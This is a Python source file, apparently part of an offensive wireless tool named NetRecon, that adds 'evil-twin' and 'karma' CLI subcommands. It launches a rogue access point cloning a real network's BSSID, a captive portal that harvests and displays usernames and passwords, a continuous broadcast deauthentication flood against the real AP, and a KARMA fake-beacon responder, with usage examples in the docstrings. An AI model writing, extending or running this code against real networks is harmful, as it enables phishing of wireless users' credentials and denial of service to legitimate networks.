"""
NetRecon — Evil Twin & KARMA CLI additions
Appended to wifi command group: evil-twin, karma subcommands.
"""

from __future__ import annotations
import time
import threading
from typing import Optional

import typer
from typing_extensions import Annotated
from rich import box
from rich.live import Live
from rich.panel import Panel
from rich.table import Table

from netrecon.utils.console import (
    console, make_table, print_error, print_info,
    print_section, print_success, print_warning, confirm_action,
)
from netrecon.utils.root_check import require_root


def _build_evil_twin_panel(ap, portal, elapsed: float) -> Panel:
    """Rich live panel for active Evil Twin session."""
    t = Table(box=box.SIMPLE, show_header=False, padding=(0, 2))
    t.add_column("Field", style="bright_cyan", no_wrap=True)
    t.add_column("Value", style="white")

    t.add_row("SSID",      ap.ssid)
    t.add_row("Channel",   str(ap.channel))
    t.add_row("Interface", ap.interface)
    t.add_row("Security",  ap.security.upper())
    t.add_row("Elapsed",   f"{elapsed:.0f}s")
    t.add_row("Clients",   str(len(ap.clients)))

    if ap.clients:
        for c in ap.clients[-5:]:
            t.add_row("  →", f"[green]{c['mac']}[/green]  [dim]{c.get('ip','—')}  {c['time']}[/dim]")

    if portal:
        t.add_row("Captive Portal", f"[green]✔ Active :{portal.port}[/green]")
        t.add_row("Creds Caught",   f"[bold red]{portal.count()}[/bold red]")
        for c in portal.get_creds()[-3:]:
            t.add_row(
                "  🔑",
                f"[yellow]{c['username']}[/yellow]:[bright_red]{c['password']}[/bright_red]  [dim]{c['ip']}[/dim]",
            )

    return Panel(
        t,
        title="[bold bright_cyan]👿 Evil Twin AP — NetRecon v2.0[/bold bright_cyan]",
        border_style="bright_cyan",
        padding=(1, 2),
    )


def register_evil_twin_commands(app: typer.Typer) -> None:
    """Register evil-twin and karma subcommands onto the wifi Typer app."""

    # ── `netrecon wifi evil-twin` ─────────────────────────────────────────────

    @app.command("evil-twin")
    def evil_twin(
        ssid: Annotated[Optional[str], typer.Option("--ssid", "-s",
            help="SSID to broadcast. Omit when --clone is used.")] = None,
        channel: Annotated[int, typer.Option("--channel", "-c",
            help="WiFi channel (1-14).")] = 6,
        interface: Annotated[str, typer.Option("-i", "--interface",
            help="AP-capable interface (NOT the monitor interface).")] = "wlan1",
        security: Annotated[str, typer.Option("--security",
            help="AP security: open or wpa2.")] = "open",
        password: Annotated[str, typer.Option("--password",
            help="WPA2 PSK (required if --security wpa2).")] = "",
        clone: Annotated[Optional[str], typer.Option("--clone",
            help=(
                "Clone a real AP's BSSID. Looks up SSID/channel from scan.\n\n"
                "Example: --clone AA:BB:CC:DD:EE:FF"
            ))] = None,
        captive_portal: Annotated[bool, typer.Option("--captive-portal",
            help="Launch captive portal to harvest credentials.")] = False,
        template: Annotated[str, typer.Option("--template",
            help="Portal template: default, hotel, coffee, custom.")] = "default",
        deauth: Annotated[bool, typer.Option("--deauth",
            help="Continuously deauth clients from the real AP.")] = False,
        ap_bssid: Annotated[Optional[str], typer.Option("--ap-bssid",
            help="Real AP BSSID (required with --deauth).")] = None,
        mon_iface: Annotated[str, typer.Option("--mon-iface",
            help="Monitor interface for deauth.")] = "wlan0mon",
        session_dir: Annotated[str, typer.Option("--session-dir")] = "output/sessions/evil_twin",
    ):
        """👿 Launch a rogue AP (Evil Twin) that mimics a legitimate network.

        \b
        EXAMPLES
          Open AP:
            sudo netrecon --cli wifi evil-twin --ssid "FreeWifi" --channel 6 -i wlan1

          WPA2 AP:
            sudo netrecon --cli wifi evil-twin --ssid "HomeNet" --security wpa2 --password abc12345

          Clone + captive portal (hotel theme):
            sudo netrecon --cli wifi evil-twin --clone AA:BB:CC:DD:EE:FF -i wlan1 \\
                          --captive-portal --template hotel

          Clone + deauth (force reconnect):
            sudo netrecon --cli wifi evil-twin --clone AA:BB:CC:DD:EE:FF -i wlan1 --deauth \\
                          --ap-bssid AA:BB:CC:DD:EE:FF --mon-iface wlan0mon
        """
        require_root()
        from netrecon.modules.evil_twin import EvilTwinAP

        if not ssid and not clone:
            print_error("Provide --ssid or --clone.")
            raise typer.Exit(1)

        if not confirm_action(f"Launch Evil Twin AP on {interface}?"):
            raise typer.Exit(0)

        ap = EvilTwinAP(
            ssid=ssid or "FreeWifi",
            channel=channel,
            interface=interface,
            security=security,
            password=password,
            bssid=clone,
        )

        if clone:
            ap.clone_target(clone, ssid or "FreeWifi", channel)

        portal = None
        if captive_portal:
            from netrecon.modules.captive_portal import CaptivePortal
            portal = CaptivePortal(template=template, session_dir=session_dir)
            portal.start()
            print_success(f"Captive portal started on :80 (template={template})")

        ap.start()
        print_success(f"Rogue AP '{ap.ssid}' active on {interface} ch{channel}")

        if deauth and ap_bssid:
            _start_deauth_loop(ap_bssid, mon_iface)

        start = time.time()
        try:
            with Live(console=console, refresh_per_second=2) as live:
                while ap.is_running():
                    live.update(_build_evil_twin_panel(ap, portal, time.time() - start))
                    time.sleep(0.5)
        except KeyboardInterrupt:
            pass
        finally:
            ap.stop()
            if portal:
                portal.stop()
            _print_et_summary(ap, portal)

    # ── `netrecon wifi karma` ─────────────────────────────────────────────────

    @app.command("karma")
    def karma(
        interface: Annotated[str, typer.Option("-i", "--interface",
            help="Monitor-mode interface (e.g. wlan0mon).")] = "wlan0mon",
        session_dir: Annotated[str, typer.Option("--session-dir")] = "output/sessions/karma",
        duration: Annotated[int, typer.Option("-d", "--duration",
            help="Seconds to run (0 = until Ctrl+C).")] = 0,
    ):
        """📡 KARMA attack — respond to all probe requests with fake beacons.

        \b
        EXAMPLE
          sudo netrecon --cli wifi karma -i wlan0mon
          sudo netrecon --cli wifi karma -i wlan0mon -d 120
        """
        require_root()
        from netrecon.modules.karma_attacker import KARMAAttacker

        karma_a = KARMAAttacker(interface=interface, session_dir=session_dir)
        karma_a.start()

        t = Table(
            title="[bold bright_cyan]📡 KARMA — Probe Monitor[/bold bright_cyan]",
            box=box.ROUNDED, border_style="bright_cyan",
            header_style="bold white on grey23",
        )
        t.add_column("Time",  style="cyan",         width=10)
        t.add_column("SSID",  style="bold bright_green", no_wrap=False)
        t.add_column("Total", style="dim",           width=7)

        deadline = time.time() + duration if duration > 0 else float("inf")
        last_count = 0
        print_info(f"KARMA running on [bold]{interface}[/bold] — Ctrl+C to stop")

        try:
            with Live(t, console=console, refresh_per_second=2):
                while karma_a._running:
                    ssids = karma_a.get_probed_ssids()
                    if len(ssids) != last_count:
                        new_t = Table(
                            title="[bold bright_cyan]📡 KARMA — Probe Monitor[/bold bright_cyan]",
                            box=box.ROUNDED, border_style="bright_cyan",
                            header_style="bold white on grey23",
                        )
                        new_t.add_column("Time",  style="cyan",              width=10)
                        new_t.add_column("SSID",  style="bold bright_green", no_wrap=False)
                        new_t.add_column("Total", style="dim",               width=7)
                        for entry in ssids[-30:]:
                            new_t.add_row(entry["first_seen"], entry["ssid"], str(len(ssids)))
                        t.__dict__.update(new_t.__dict__)
                        last_count = len(ssids)
                    if time.time() >= deadline:
                        break
                    time.sleep(0.5)
        except KeyboardInterrupt:
            pass
        finally:
            karma_a.stop()
            ssids = karma_a.get_probed_ssids()
            print_success(f"KARMA stopped. Captured {len(ssids)} unique SSIDs → {session_dir}/probed_ssids.txt")
            if ssids:
                st = make_table("Probed SSIDs", [("SSID", "key"), ("First Seen", "muted")])
                for entry in ssids:
                    st.add_row(entry["ssid"], entry["first_seen"])
                console.print(st)


def _start_deauth_loop(ap_bssid: str, mon_iface: str) -> None:
    """Launch background deauth flood targeting real AP clients."""
    def _loop():
        from netrecon.core.deauth import send_deauth
        while True:
            try:
                send_deauth(mon_iface, ap_bssid, "ff:ff:ff:ff:ff:ff", count=5, interval=0.1)
                time.sleep(2)
            except Exception:
                time.sleep(2)
    threading.Thread(target=_loop, daemon=True, name="et-deauth").start()


def _print_et_summary(ap, portal) -> None:
    print_section("Evil Twin Session Summary")
    t = make_table("Session", [("Metric", "key"), ("Value", "value")])
    t.add_row("SSID",    ap.ssid)
    t.add_row("Clients", str(len(ap.clients)))
    if portal:
        t.add_row("Portal Creds", str(portal.count()))
        for c in portal.get_creds():
            t.add_row("  Cred", f"{c['username']} / {c['password']}")
    console.print(t)
